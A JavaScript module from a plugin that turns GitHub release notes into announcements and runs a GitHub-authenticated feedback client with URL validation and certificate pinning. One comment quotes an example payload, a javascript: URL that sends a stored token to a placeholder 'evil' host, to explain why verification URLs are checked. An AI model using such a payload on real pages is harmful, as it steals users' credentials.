/**
 * Version-bound release announcements and feedback transport.
 *
 * The plugin announces releases only after an installed version changes, from
 * the GitHub release/tag artifact for that exact version. The feedback client
 * lives here because the signed release set is pinned at the file ceiling that
 * older upgraders enforce (`MAX_FILES` in the 1.3.1 / 2.5.9 readers).
 *
 * @module src/feed.js
 */

import fs from 'node:fs'
import path from 'node:path'
import https from 'node:https'
import tls from 'node:tls'
import { loadEacRootCa } from './eac.js'
import { RELEASE_REPOSITORY, fetchReleaseNotes } from '../packages/standalone/release-notes.mjs'

// ── version-bound release announcements ─────────────────────────────────────
//
// The plugin no longer polls an owner-editable announcement feed. After an
// installed version changes, this store fetches that exact release's
// introduction from the GitHub tag artifact (or the Release body as a
// fallback) and exposes it through the existing announcement center. A fresh
// install records its baseline silently; only a real version change creates a
// new announcement.

const RELEASE_MAX_ANNOUNCEMENTS = 20
const RELEASE_MAX_HTML_CHARS = 96 * 1024
const RELEASE_VERSION = /^[0-9]+\.[0-9]+\.[0-9]+(?:[-+][0-9A-Za-z.+-]+)?$/

function releaseVersionOf(value) {
  const version = String(value ?? '').trim().replace(/^v/, '')
  return RELEASE_VERSION.test(version) ? version : ''
}

function releaseLink(version, repo = RELEASE_REPOSITORY) {
  return {
    url: `https://github.com/${repo}/releases/tag/v${version}`,
    label: '查看 GitHub 发布说明',
  }
}

/** Turn one fetched release introduction into the announcement-center shape. */
export function releaseAnnouncementItem(intro, now = Date.now()) {
  const version = releaseVersionOf(intro?.version)
  if (version === '' || typeof intro?.html !== 'string' || intro.html.trim() === '') return null
  return {
    id: `release-v${version}`,
    title: `v${version} 更新说明`,
    level: 'update',
    version,
    html: intro.html.slice(0, RELEASE_MAX_HTML_CHARS),
    createdAt: Number.isFinite(intro.publishedAt) && intro.publishedAt > 0 ? intro.publishedAt : now,
    link: releaseLink(version, intro.repo ?? RELEASE_REPOSITORY),
  }
}

/** Fetch the GitHub artifact introduction for one exact version. */
export async function fetchReleaseIntro(version, {
  fetchImpl = fetch, timeoutMs = 8000, signal, repo = RELEASE_REPOSITORY,
} = {}) {
  const normalized = releaseVersionOf(version)
  if (normalized === '') return null
  const notes = await fetchReleaseNotes(`v${normalized}`, { fetchImpl, timeoutMs, signal, repo })
  if (notes === null) return null
  const item = releaseAnnouncementItem({ ...notes, repo })
  if (item === null) return null
  return { ...notes, ...item, repo }
}

function normalizeStoredReleaseItem(row) {
  if (row === null || typeof row !== 'object' || Array.isArray(row)) return null
  const version = releaseVersionOf(row.version)
  if (version === '' || row.id !== `release-v${version}` || row.level !== 'update') return null
  if (typeof row.title !== 'string' || row.title.trim() === '' || row.title.length > 200) return null
  if (typeof row.html !== 'string' || row.html.length > RELEASE_MAX_HTML_CHARS) return null
  const createdAt = Number(row.createdAt)
  if (!Number.isFinite(createdAt) || createdAt < 0) return null
  if (row.link === null || typeof row.link !== 'object' || typeof row.link.url !== 'string'
    || !/^https:\/\/github\.com\//i.test(row.link.url)) return null
  return {
    id: row.id,
    title: row.title.trim(),
    level: 'update',
    version,
    html: row.html,
    createdAt,
    link: {
      url: row.link.url,
      label: typeof row.link.label === 'string' ? row.link.label.slice(0, 100) : '',
    },
  }
}

/** Persistent list of release introductions announced after version updates. */
export class ReleaseAnnouncementStore {
  constructor({ cacheFile, fetchIntro, onArrival, log = () => {} }) {
    this.deps = { cacheFile, fetchIntro, onArrival, log }
    this.state = { fetchedAt: 0, source: '', pendingVersion: '', announcements: [] }
    this.error = ''
    this.polling = null
    this.closed = false
    this.abort = new AbortController()
  }

  load(disk = this.readDisk()) {
    try {
      const parsed = JSON.parse(disk ?? '')
      const rows = Array.isArray(parsed?.announcements) ? parsed.announcements : []
      const seen = new Set()
      const announcements = []
      for (const row of rows.slice(0, RELEASE_MAX_ANNOUNCEMENTS)) {
        const item = normalizeStoredReleaseItem(row)
        if (item === null || seen.has(item.id)) continue
        seen.add(item.id)
        announcements.push(item)
      }
      this.state = {
        fetchedAt: Number(parsed?.fetchedAt) || 0,
        source: typeof parsed?.source === 'string' ? parsed.source.slice(0, 500) : '',
        pendingVersion: releaseVersionOf(parsed?.pendingVersion),
        announcements,
      }
    } catch {
      this.state = { fetchedAt: 0, source: '', pendingVersion: '', announcements: [] }
    }
    return this.state
  }

  readDisk() {
    try { return fs.readFileSync(this.deps.cacheFile, 'utf8') } catch { return '' }
  }

  persist() {
    try {
      fs.mkdirSync(path.dirname(this.deps.cacheFile), { recursive: true })
      const temp = `${this.deps.cacheFile}.${process.pid}.tmp`
      fs.writeFileSync(temp, JSON.stringify(this.state))
      fs.renameSync(temp, this.deps.cacheFile)
    } catch (error) {
      this.deps.log?.(`our-free-model: could not persist release announcements (${error?.message ?? error})`)
    }
  }

  /** Queue the release introduction for a version the user just installed. */
  noteUpdate(version) {
    const normalized = releaseVersionOf(version)
    if (normalized === '' || this.closed) return ''
    if (!this.state.announcements.some(item => item.version === normalized)) {
      this.state.pendingVersion = normalized
      this.persist()
    }
    return this.state.pendingVersion
  }

  get pendingVersion() { return this.state.pendingVersion }

  /** Fetch the queued release introduction. Concurrent callers share the request. */
  refresh() {
    if (this.polling !== null) return this.polling
    const pending = this.state.pendingVersion
    if (pending === '' || this.closed) {
      return Promise.resolve({ arrived: [], total: this.state.announcements.length, source: this.state.source })
    }
    this.polling = (async () => {
      try {
        const fetchIntro = this.deps.fetchIntro ?? ((version, options) => fetchReleaseIntro(version, {
          fetchImpl: fetch, signal: this.abort.signal,
        }))
        const intro = await fetchIntro(pending, { signal: this.abort.signal })
        if (this.closed) return { arrived: [], total: this.state.announcements.length, source: this.state.source }
        if (intro === null || intro === undefined) {
          this.error = `release introduction unavailable for v${pending}`
          this.deps.log?.(`our-free-model: ${this.error}`)
          return { arrived: [], total: this.state.announcements.length, source: this.state.source }
        }
        const item = releaseAnnouncementItem({ ...intro, version: intro.version ?? pending })
        if (item === null) {
          this.error = `release introduction invalid for v${pending}`
          this.deps.log?.(`our-free-model: ${this.error}`)
          return { arrived: [], total: this.state.announcements.length, source: this.state.source }
        }
        const existed = this.state.announcements.some(row => row.id === item.id)
        if (!existed) {
          this.state.announcements = [item, ...this.state.announcements].slice(0, RELEASE_MAX_ANNOUNCEMENTS)
        }
        this.state.fetchedAt = Date.now()
        this.state.source = typeof intro.source === 'string' ? intro.source.slice(0, 500) : ''
        this.state.pendingVersion = ''
        this.error = ''
        this.persist()
        if (!existed) this.deps.onArrival?.([item])
        return {
          arrived: existed ? [] : [item],
          total: this.state.announcements.length,
          source: this.state.source,
        }
      } catch (error) {
        if (!this.closed) {
          this.error = String(error?.message ?? error)
          this.deps.log?.(`our-free-model: release introduction failed (${this.error})`)
        }
        return { arrived: [], total: this.state.announcements.length, source: this.state.source }
      } finally {
        this.polling = null
      }
    })()
    return this.polling
  }

  /** Snapshot for the settings page and push payload. */
  view({ ackedIds = [] } = {}) {
    const acked = ackedIds instanceof Set ? ackedIds : new Set(ackedIds)
    const items = this.state.announcements
      .map(item => ({ ...item, acked: acked.has(item.id) }))
      .sort((left, right) => right.createdAt - left.createdAt || right.version.localeCompare(left.version, 'en'))
    return {
      items,
      unread: items.filter(item => item.acked !== true).length,
      fetchedAt: this.state.fetchedAt,
      source: this.state.source,
      error: this.error,
      lastError: this.error,
    }
  }

  dispose() {
    this.closed = true
    this.abort.abort()
  }
}

// ── the feedback form ────────────────────────────────────────────────────────
//
// Same reasoning as `packages/standalone/feedback.mjs`, which this mirrors: the
// browser never talks to the collector directly. Two reasons, both load-bearing.
//
//  1. The settings page is served from a loopback origin, so a direct call is
//     blocked by same-origin policy and the page cannot read the answer.
//  2. The login token must stay on this machine (`settings.feedbackAuth`). The
//     page is told *who* is signed in and never receives the token, so a script
//     injected into the page cannot steal a credential that submits as the user.
//
// It is deliberately not shared with `src/eac-login.js`. Both speak device flow,
// but that one is bound to the paid EAC gateway and validates a star; a change
// made for feedback must never be able to break the paid lane.

// 显式 feedbackUrl 优先。旧地址仍可显式指定，保留其私有根证书校验。
const FEEDBACK_DEFAULT_BASE = 'https://64.178.100.105/feedback'
const FEEDBACK_MAX_TITLE = 120
const FEEDBACK_MAX_DETAIL = 8000
const FEEDBACK_KINDS = new Set(['bug', 'wish'])

// The default collector shares the EAC gateway's private Caddy root and is an
// IP literal, so there is no public chain to validate. Pin the embedded root
// for the two official hosts only; a self-hosted collector keeps the public trust store.
const FEEDBACK_PINNED_HOSTS = new Set(['202.189.51.40', new URL(FEEDBACK_DEFAULT_BASE).hostname])
let feedbackPinnedTrust

function feedbackTrustList() {
  feedbackPinnedTrust ??= [...tls.rootCertificates, loadEacRootCa()]
  return feedbackPinnedTrust
}

/** A fetch-shaped request over `node:https`, so a pinned `ca` can be passed. */
function feedbackPinnedRequest(target, init) {
  return new Promise((resolve, reject) => {
    const body = init.body === undefined ? undefined : String(init.body)
    const request = https.request({
      hostname: target.hostname,
      port: target.port || 443,
      path: `${target.pathname}${target.search}`,
      method: init.method ?? 'GET',
      ca: feedbackTrustList(),
      headers: {
        ...(init.headers ?? {}),
        ...(body === undefined ? {} : { 'content-length': Buffer.byteLength(body) }),
      },
      signal: init.signal,
    }, response => {
      const chunks = []
      response.on('data', chunk => chunks.push(Buffer.from(chunk)))
      response.on('error', reject)
      response.on('end', () => {
        const text = Buffer.concat(chunks).toString('utf8')
        resolve({
          ok: response.statusCode >= 200 && response.statusCode < 300,
          status: response.statusCode,
          text: async () => text,
          json: async () => JSON.parse(text),
        })
      })
    })
    request.on('error', reject)
    if (body !== undefined) request.write(body)
    request.end()
  })
}

/**
 * The default transport for collector calls. Only the pinned host leaves the
 * global fetch; every other URL is whatever the caller's fetch would have done.
 */
function feedbackFetch(url, init = {}) {
  let target
  try { target = new URL(url) } catch { return fetch(url, init) }
  return FEEDBACK_PINNED_HOSTS.has(target.hostname) ? feedbackPinnedRequest(target, init) : fetch(url, init)
}

const feedbackFail = (statusCode, message) => Object.assign(new Error(message), { statusCode })

/**
 * The collector's base address: origin *and* path, never just the origin.
 *
 * The service is mounted under `/feedback/*` by the reverse proxy, which strips
 * that prefix before forwarding. Keeping the pathname is therefore mandatory;
 * an earlier version returned `parsed.origin` and dropped it, so every request
 * landed on `/api/*` at the panel root and answered 404 — sign-in and submit
 * were both dead while the health check still looked fine.
 *
 * https only, except loopback http, which never leaves the machine and is what
 * lets a local collector (and the test suites) work.
 */
export function feedbackBaseOf(settings) {
  const raw = typeof settings()?.feedbackUrl === 'string' ? settings().feedbackUrl.trim() : ''
  const value = raw || FEEDBACK_DEFAULT_BASE
  if (value === '') throw feedbackFail(503, '反馈服务已关闭；如需自建收集器，请在设置中填写 feedbackUrl')
  let parsed
  try { parsed = new URL(value) } catch { throw feedbackFail(400, '反馈服务器地址无效') }
  const loopback = ['127.0.0.1', 'localhost', '[::1]'].includes(parsed.hostname)
  if (parsed.protocol !== 'https:' && !(loopback && parsed.protocol === 'http:')) {
    throw feedbackFail(400, '反馈服务器必须是 https 地址（本机调试可用 http）')
  }
  if (parsed.username || parsed.password) throw feedbackFail(400, '反馈服务器地址不能包含凭据')
  if (parsed.search || parsed.hash) throw feedbackFail(400, '反馈服务器地址不能带查询串或片段')
  // Trailing slashes dropped; `/api/...` is appended at each call site.
  return `${parsed.origin}${parsed.pathname}`.replace(/\/+$/, '')
}

/**
 * The GitHub device-flow verification address, as the page is allowed to see it.
 *
 * `verifyUrl` arrives from the collector and goes straight into an `href` and a
 * `window.open`, so it is a URL the *page* will navigate to — an unvalidated one
 * is a script sink: a compromised or misconfigured collector could answer
 * `javascript:fetch('//evil/'+localStorage.token)` and the settings page would
 * run it on the user's click, in the same origin that holds the management
 * session. React 19 turns a `javascript:` href into a throwing URL, which caps
 * the damage to one href — but the `window.open` beside it is a plain browser
 * call and takes any scheme the browser will follow, and a future React that
 * stops warning is not a defence.
 *
 * So only https to a host is accepted, plus loopback http for a local collector
 * (the same exception `feedbackBaseOf` makes). Anything else degrades to the
 * canonical device page rather than failing the sign-in: a user who cannot see
 * the code has no way forward, and the code is what the page shows next to it.
 *
 * @param {unknown} value - the collector's `verifyUrl`.
 * @returns {string} a safe absolute http(s) URL.
 */
export function safeVerifyUrl(value) {
  const fallback = 'https://github.com/login/device'
  if (typeof value !== 'string' || value === '' || value.length > 2048) return fallback
  let parsed
  try { parsed = new URL(value.trim()) } catch { return fallback }
  if (parsed.username || parsed.password) return fallback
  const loopback = ['127.0.0.1', 'localhost', '[::1]'].includes(parsed.hostname)
  if (parsed.protocol !== 'https:' && !(loopback && parsed.protocol === 'http:')) return fallback
  return parsed.href
}

async function feedbackCall(url, init = {}, fetchImpl = feedbackFetch) {
  let response
  try {
    response = await fetchImpl(url, {
      ...init,
      headers: { accept: 'application/json', ...(init.headers ?? {}) },
      signal: AbortSignal.timeout(20_000),
    })
  } catch { throw feedbackFail(502, '反馈服务器暂时无法连接，请稍后重试') }
  const body = await response.json().catch(() => null)
  if (!response.ok) {
    // The server's own short code travels; the response body does not, because
    // a collector may echo request content back in it.
    const code = typeof body?.error === 'string' ? body.error.slice(0, 40) : `HTTP ${response.status}`
    // Two codes the collector returns have a meaning the user can act on, and
    // neither reads as an action in its raw form. `unconfigured` is an operator
    // problem (the collector has no GitHub OAuth App, so device flow can never
    // start), and `device_flow_disabled` is the one setting GitHub only exposes
    // in its own web UI. Saying "错误：unconfigured" to a user hides both.
    if (code === 'unconfigured') {
      throw Object.assign(feedbackFail(502, '反馈服务尚未启用 GitHub 登录，请联系维护者配置后再试'), { upstreamStatus: response.status })
    }
    if (code === 'device_flow_disabled') {
      throw Object.assign(feedbackFail(502, '反馈服务的 GitHub 应用未启用 Device Flow，请联系维护者'), { upstreamStatus: response.status })
    }
    // The upstream status is tagged for the caller: a 401 there means *this*
    // install's feedback token is stale, not that the management session died.
    throw Object.assign(feedbackFail(502, `反馈服务器返回错误：${code}`), { upstreamStatus: response.status })
  }
  return body ?? {}
}

/**
 * @param {object} deps
 * @param {() => {feedbackUrl?: string, feedbackAuth?: object|null}} deps.settings
 * @param {(patch: object) => void} deps.persist - merge into the settings store
 * @param {typeof fetch} [deps.fetch] - injection point for the test suites
 */
export function createFeedback({ settings, persist, fetch: fetchImpl = feedbackFetch }) {
  const call = (url, init) => feedbackCall(url, init, fetchImpl)
  const token = () => {
    const value = settings()?.feedbackAuth
    if (!value?.base || value.base !== feedbackBaseOf(settings)) return null
    return value !== null && typeof value === 'object' && typeof value.token === 'string' && value.token !== '' ? value : null
  }
  return {
    /** Current sign-in state. The token itself never leaves this process. */
    status() {
      const value = token()
      return value === null ? { signedIn: false, login: '' } : { signedIn: true, login: String(value.login ?? '') }
    },
    /** Begin device flow: the user code and verification URL go to the page; the token is collected by `poll`. */
    async start() {
      const body = await call(`${feedbackBaseOf(settings)}/api/auth/start`, { method: 'POST' })
      if (typeof body.session !== 'string' || typeof body.userCode !== 'string') {
        throw feedbackFail(502, '反馈服务器返回了无法识别的登录响应')
      }
      return {
        session: body.session,
        userCode: body.userCode,
        verifyUrl: safeVerifyUrl(body.verifyUrl),
        expiresIn: Number(body.expiresIn) || 900,
      }
    },
    /** Poll the authorization; on success the token is written to this machine's settings. */
    async poll({ session } = {}) {
      if (typeof session !== 'string' || session === '' || session.length > 200) throw feedbackFail(400, '登录会话无效')
      const base = feedbackBaseOf(settings)
      const body = await call(`${base}/api/auth/poll`, {
        method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ session }),
      })
      if (body.status === 'ok') {
        if (typeof body.token !== 'string' || body.token === '') throw feedbackFail(502, '反馈服务器未返回登录令牌')
        persist({ feedbackAuth: { base, token: body.token, login: String(body.login ?? ''), at: Date.now() } })
        return { status: 'ok', login: String(body.login ?? '') }
      }
      if (body.status === 'pending') return { status: 'pending' }
      if (body.status === 'expired') return { status: 'expired' }
      if (body.status === 'denied') return { status: 'denied', error: String(body.error ?? '') }
      throw feedbackFail(502, '反馈服务器返回了无法识别的登录状态')
    },
    /** Sign out locally only. The collector's token expires on its own; there is no remote revoke to call. */
    signOut() {
      persist({ feedbackAuth: null })
      return { signedIn: false, login: '' }
    },
    /** Submit one report. Anonymous reports are refused: an unreachable reporter cannot be followed up. */
    async submit(patch) {
      const auth = token()
      if (auth === null) throw feedbackFail(401, '请先用 GitHub 登录再提交反馈')
      const kind = typeof patch?.kind === 'string' ? patch.kind : ''
      const title = typeof patch?.title === 'string' ? patch.title.trim() : ''
      const detail = typeof patch?.detail === 'string' ? patch.detail.trim() : ''
      if (!FEEDBACK_KINDS.has(kind)) throw feedbackFail(400, '请选择反馈类型')
      if (title === '') throw feedbackFail(400, '请填写标题')
      if (title.length > FEEDBACK_MAX_TITLE) throw feedbackFail(400, `标题不能超过 ${FEEDBACK_MAX_TITLE} 字`)
      if (detail === '') throw feedbackFail(400, '请描述你遇到的问题或想要的功能')
      if (detail.length > FEEDBACK_MAX_DETAIL) throw feedbackFail(400, `描述不能超过 ${FEEDBACK_MAX_DETAIL} 字`)
      let body
      try {
        body = await call(`${feedbackBaseOf(settings)}/api/feedback`, {
          method: 'POST',
          headers: { 'content-type': 'application/json', authorization: `Bearer ${auth.token}` },
          body: JSON.stringify({
            kind, title, detail,
            version: String(patch?.version ?? '').slice(0, 64),
            platform: String(patch?.platform ?? '').slice(0, 64),
            page: String(patch?.page ?? '').slice(0, 64),
          }),
        })
      } catch (error) {
        // The collector no longer recognizes this token (it restarted and lost
        // its in-memory sessions, or the 7-day window lapsed). Clear the local
        // copy so the page falls back to "signed out" and the next click starts
        // a fresh device flow, instead of leaving a submit button that can only
        // ever fail.
        if (error?.upstreamStatus === 401) {
          persist({ feedbackAuth: null })
          throw feedbackFail(401, '反馈登录已失效，请重新用 GitHub 登录。')
        }
        throw error
      }
      // No id means it was not stored: a proxy's 200 HTML error page lands here
      // too, and returning an empty receipt would clear the user's text while
      // handing them nothing to follow up with.
      if (typeof body.id !== 'string' || body.id === '') throw feedbackFail(502, '反馈服务器没有返回单号，请稍后重试')
      return { id: body.id }
    },
  }
}
